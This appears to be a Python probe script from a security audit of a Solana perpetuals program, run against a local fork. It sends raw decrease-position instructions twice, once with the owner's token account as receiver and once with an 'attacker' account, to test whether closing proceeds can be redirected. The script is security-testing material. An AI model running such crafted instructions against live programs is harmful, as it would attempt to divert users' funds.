import sys, json
sys.path.insert(0, "/workspace/project/tests")
from harness import *
from raw_cpi import probe_raw_ix
from solders.keypair import Keypair
D = bytes([74,198,195,86,193,99,1,79])
WSOL = Pubkey.from_string("So11111111111111111111111111111111111111112")
payer = Keypair.from_json(open("/workspace/project/keys/payer.json").read())
fk = Fork(payer=payer); user=payer.pubkey(); owner=owner_pda(user)
pos = position_pda(owner, POOL, CUSTODY_SOL, CUSTODY_SOL, SIDE_LONG)
def u64(v): return int(v).to_bytes(8,"little")
def opt(v): return b"\x00" if v is None else b"\x01"+u64(v)

attacker = Keypair()
import time
for _ in range(5):
    try:
        fk.set_token_account(attacker.pubkey(), WSOL, 0); break
    except AssertionError:
        time.sleep(2)
out={}
for label, counter, receiving in [
    ("owner_ata",   5, ata(owner, WSOL)),
    ("attacker_ata",6, ata(attacker.pubkey(), WSOL)),
]:
    req = position_request_pda(pos, counter, REQUEST_CHANGE_DECREASE)
    req_ata = ata(req, WSOL)
    data = u64(0)+u64(0)+u64(100)+opt(None)+b"\x01\x01"+u64(counter)  # entirePosition = Some(true)
    accts=[(owner,True),(receiving,True),(PERPETUALS,False),(POOL,False),(pos,False),(req,True),
           (req_ata,True),(CUSTODY_SOL,False),(CUSTODY_SOL,False),(WSOL,False),(JUP,False),
           (TOKEN_PROGRAM,False),(ATA_PROGRAM,False),(SYSTEM_PROGRAM,False),(event_authority(),False),(JUP,False)]
    r = fk.send([probe_raw_ix(user,owner,accts,D,data)],[payer],label=label)
    msg=(r.get("err") or {}).get("message","") or ""
    code = msg.split("Error Code:")[1].split(".")[0].strip() if "Error Code:" in msg else ("OK" if r["ok"] else "?")
    print(f"\n=== {label} === ok={r['ok']} code={code}")
    for l in msg.splitlines():
        if "Error Message" in l or "Instruction:" in l or "Left" in l or "Right" in l or "probe_raw" in l:
            print("   ", l.strip()[:150])
    out[label]={"ok":r["ok"],"code":code}
json.dump(out, open("/workspace/logs/phase1_decrease4.json","w"), indent=1)
